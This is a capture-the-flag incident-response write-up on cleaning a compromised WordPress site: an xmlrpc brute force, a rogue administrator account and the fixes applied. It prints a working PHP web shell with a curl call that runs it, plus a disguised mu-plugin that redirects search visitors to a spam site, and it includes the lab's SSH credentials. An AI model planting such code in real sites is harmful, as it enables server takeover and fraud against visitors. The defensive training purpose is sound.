# Hollow Press - writeup

**Category :** Responder
**Auteur :** Simple0x0
**Points :** 200
**Description :**
Kora Design Studio, ticket d'incident

Les clients qui nous trouvent via un moteur de recherche sont redirigés vers un site de spam. Notre hébergeur signale également des milliers de requêtes vers xmlrpc.php cette nuit.

Vous êtes l'administrateur système de garde. Le site doit rester en ligne. Découvrez ce que l'intrus a fait et annulez-le entièrement.

Accès
SSH: admin : NDHh0!!0w2026


## Summary

Kora Design Studio's WordPress site was compromised through its legacy remote management interface, which let login guesses through with no limit on attempts, combined with a weak administrator password. Once in, the attacker dropped a hidden web shell into the images folder, created a second administrator account, and installed an invisible plugin redirecting visitors coming from search engines to a spam site.

## What the investigation shows

Start with the web server log, which records every request the attacker made. This shows the last requests, newest at the bottom.

```bash
admin@kora-studio:~$ sudo tail -n 5 /var/log/apache2/access.log
192.0.2.45 - - [21/Nov/2026:03:01:41 +0000] "POST /xmlrpc.php HTTP/1.1" 200 384 "-" "Mozilla/4.0 (compatible; MSIE 8.0; Windows NT 6.0)"
192.0.2.45 - - [21/Nov/2026:03:01:43 +0000] "POST /xmlrpc.php HTTP/1.1" 200 412 "-" "Mozilla/4.0 (compatible; MSIE 8.0; Windows NT 6.0)"
192.0.2.45 - - [21/Nov/2026:03:01:45 +0000] "POST /xmlrpc.php HTTP/1.1" 200 393 "-" "Mozilla/4.0 (compatible; MSIE 8.0; Windows NT 6.0)"
192.0.2.45 - - [21/Nov/2026:03:01:48 +0000] "POST /xmlrpc.php HTTP/1.1" 200 387 "-" "Mozilla/4.0 (compatible; MSIE 8.0; Windows NT 6.0)"
192.0.2.45 - - [21/Nov/2026:03:01:50 +0000] "POST /xmlrpc.php HTTP/1.1" 200 416 "-" "Mozilla/4.0 (compatible; MSIE 8.0; Windows NT 6.0)"
192.0.2.45 - - [21/Nov/2026:03:01:51 +0000] "POST /xmlrpc.php HTTP/1.1" 200 387 "-" "Mozilla/4.0 (compatible; MSIE 8.0; Windows NT 6.0)"
192.0.2.45 - - [21/Nov/2026:03:01:54 +0000] "POST /xmlrpc.php HTTP/1.1" 200 386 "-" "Mozilla/4.0 (compatible; MSIE 8.0; Windows NT 6.0)"
192.0.2.45 - - [21/Nov/2026:03:01:57 +0000] "POST /xmlrpc.php HTTP/1.1" 200 395 "-" "Mozilla/4.0 (compatible; MSIE 8.0; Windows NT 6.0)"
192.0.2.45 - - [21/Nov/2026:03:01:59 +0000] "POST /xmlrpc.php HTTP/1.1" 200 408 "-" "Mozilla/4.0 (compatible; MSIE 8.0; Windows NT 6.0)"
192.0.2.45 - - [21/Nov/2026:03:02:01 +0000] "POST /xmlrpc.php HTTP/1.1" 200 412 "-" "Mozilla/4.0 (compatible; MSIE 8.0; Windows NT 6.0)"
192.0.2.45 - - [21/Nov/2026:03:02:02 +0000] "POST /xmlrpc.php HTTP/1.1" 200 392 "-" "Mozilla/4.0 (compatible; MSIE 8.0; Windows NT 6.0)"
192.0.2.45 - - [21/Nov/2026:03:02:05 +0000] "POST /xmlrpc.php HTTP/1.1" 200 404 "-" "Mozilla/4.0 (compatible; MSIE 8.0; Windows NT 6.0)"
192.0.2.45 - - [21/Nov/2026:03:12:07 +0000] "POST /wp-login.php HTTP/1.1" 302 0 "http://192.0.2.45/" "Mozilla/4.0 (compatible; MSIE 8.0; Windows NT 6.0)"
192.0.2.45 - - [21/Nov/2026:03:12:09 +0000] "GET /wp-admin/ HTTP/1.1" 200 24560 "-" "Mozilla/4.0 (compatible; MSIE 8.0; Windows NT 6.0)"
192.0.2.45 - - [21/Nov/2026:03:13:02 +0000] "GET /wp-admin/user-new.php HTTP/1.1" 200 18211 "-" "Mozilla/4.0 (compatible; MSIE 8.0; Windows NT 6.0)"
192.0.2.45 - - [21/Nov/2026:03:13:40 +0000] "POST /wp-admin/user-new.php HTTP/1.1" 302 0 "-" "Mozilla/4.0 (compatible; MSIE 8.0; Windows NT 6.0)"
192.0.2.45 - - [21/Nov/2026:03:15:18 +0000] "POST /wp-admin/async-upload.php HTTP/1.1" 200 512 "-" "Mozilla/4.0 (compatible; MSIE 8.0; Windows NT 6.0)"
192.0.2.45 - - [21/Nov/2026:03:16:04 +0000] "GET /wp-content/uploads/2024/05/img-cache.php?k=ndh HTTP/1.1" 200 19 "-" "Mozilla/4.0 (compatible; MSIE 8.0; Windows NT 6.0)"
192.0.2.45 - - [21/Nov/2026:03:21:33 +0000] "GET /wp-content/uploads/2024/05/img-cache.php?k=ndh HTTP/1.1" 200 19 "-" "Mozilla/4.0 (compatible; MSIE 8.0; Windows NT 6.0)"
```

The log shows hundreds of requests sent to `xmlrpc.php` from the same address, then a successful login, followed by a new administrator account being created.

![Screenshot: excerpt from the log showing the attempts followed by the successful login](image/01-journal-acces.png)

The log ends with requests to a file in the uploads folder. List that folder to see what is in it, then check its type and content.

```bash
admin@kora-studio:~$ ls /var/www/html/wp-content/uploads/2024/05
hero.jpg  img-cache.php
admin@kora-studio:~$ file /var/www/html/wp-content/uploads/2024/05/img-cache.php
img-cache.php: PHP script, ASCII text
admin@kora-studio:~$ cat /var/www/html/wp-content/uploads/2024/05/img-cache.php
<?php
// Looks like a small cache helper; actually runs whatever command is passed to it.
if (($_GET['k'] ?? '') === 'ndh') {
    system($_GET['cmd'] ?? 'id');
}
```

A file with an unassuming name sits in a folder meant to only hold images, because PHP execution was never blocked there. `file` shows it is a PHP script despite the image-sounding name, and reading it shows why: it runs whatever command is passed in `cmd=`.

To confirm it really is a web shell, call it the way the attacker did. It answers with the output of the command `id`, so anyone with the URL can run commands on the server.

```bash
admin@kora-studio:~$ curl -s 'http://localhost/wp-content/uploads/2024/05/img-cache.php?k=ndh&cmd=id'
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

![Screenshot: the hidden web shell, and a command run through it](image/02-fichier-cache.png)

## Weaknesses found and how they were fixed

### 1. Management interface open to guessing, and a weak password

Block access to `xmlrpc.php` in `.htaccess` so password guesses can no longer be sent through it, then replace the weak administrator password.

```bash
admin@kora-studio:~$ sudo sh -c 'printf "\n<Files \"xmlrpc.php\">\n    Require all denied\n</Files>\n" >> /var/www/html/.htaccess'
[sudo] password for admin: 
admin@kora-studio:~$ cat /var/www/html/.htaccess

<Files "xmlrpc.php">
    Require all denied
</Files>
admin@kora-studio:~$ sudo wp --allow-root --path=/var/www/html user update sitemanager --user_pass='Kora-New-Str0ng!'
Success: Updated user 1.
admin@kora-studio:~$ 
```
![Screenshot: xmlrpc.php blocked and the password changed](image/03-first-fix.png)

### 2. Hidden executable file in the images folder

Delete the web shell, then turn off PHP execution in the uploads folder so a file planted there can never run again.

```bash
admin@kora-studio:~$ sudo rm /var/www/html/wp-content/uploads/2024/05/img-cache.php
admin@kora-studio:~$ sudo sh -c 'printf "php_flag engine off\n" > /var/www/html/wp-content/uploads/.htaccess'
```
![Screenshot: the planted file removed and PHP execution blocked in uploads](image/04-correction-uploads.png)

![Screenshot: second fix applied](image/05-second-fix.png)

### 3. Extra administrator account and hidden redirect

List the administrators and compare their registration dates.

```bash
admin@kora-studio:~$ sudo wp --allow-root --path=/var/www/html user list --role=administrator
+----+-------------+--------------+-----------------------------+---------------------+---------------+
| ID | user_login  | display_name | user_email                  | user_registered     | roles         |
+----+-------------+--------------+-----------------------------+---------------------+---------------+
| 1  | sitemanager | sitemanager  | hello@koradesign.ndh        | 2024-05-02 09:14:27 | administrator |
| 2  | wp-support  | wp-support   | support@wp-helpdesk-r4k.com | 2026-11-21 03:13:40 | administrator |
+----+-------------+--------------+-----------------------------+---------------------+---------------+
```

`wp-support` is the intruder's account: it was registered on 21 November at 03:13:40, the exact second the log shows the `POST /wp-admin/user-new.php`, while the owner's account dates from May 2024. Its name and an unknown address also do not belong to the studio. Delete it.

```bash
admin@kora-studio:~$ sudo wp --allow-root --path=/var/www/html user delete wp-support --yes
Success: Removed user 2 from http://localhost.
```
The visitors sent to a spam site must be redirected by something on the server. The `mu-plugins` folder holds "must-use" plugins, which WordPress loads automatically and which do not appear in the plugin screen of the dashboard, so it is a good hiding place. List it and read what is there.

```bash
admin@kora-studio:~$ ls /var/www/html/wp-content/mu-plugins
seo-helper.php
admin@kora-studio:~$ cat /var/www/html/wp-content/mu-plugins/seo-helper.php 
<?php
/*
 * Plugin Name: SEO Helper
 * Description: Search traffic helper.
 */
add_action('init', function () {
    $ref = $_SERVER['HTTP_REFERER'] ?? '';
    if ($ref !== '' && preg_match('/google|bing/i', $ref) && !is_admin() && !defined('WP_CLI')) {
        wp_redirect('http://hot-offers-xshyss.com/offers');
        exit;
    }
});
admin@kora-studio:~$
```

The plugin sends every visitor who arrives from Google or Bing to `hot-offers-xshyss.com`, a spam site, and skips administrators and WP-CLI so that the owner never notices. Delete it.

```bash
admin@kora-studio:~$ sudo rm /var/www/html/wp-content/mu-plugins/seo-helper.php
```

![Screenshot: the rogue account and redirect plugin removed](image/06-mailicious-plugin-removed.png)

## Verification

All three checks on the verification page pass green, and the site stayed online throughout the operation.

![Screenshot: all three verification checks green](image/07-verification-ok.png)

## Flag

`NDH{7h3_H@!!0w_b6b834a5de4bfb46}` (shown as an example only; each instance has its own flag)

## Tools used

- reading the web server log
- `file` to identify the planted file, `curl` to confirm it runs commands
- `wp` (WordPress's command-line tool) for accounts and the password
- editing `.htaccess` to block the management interface and PHP execution in the uploads folder
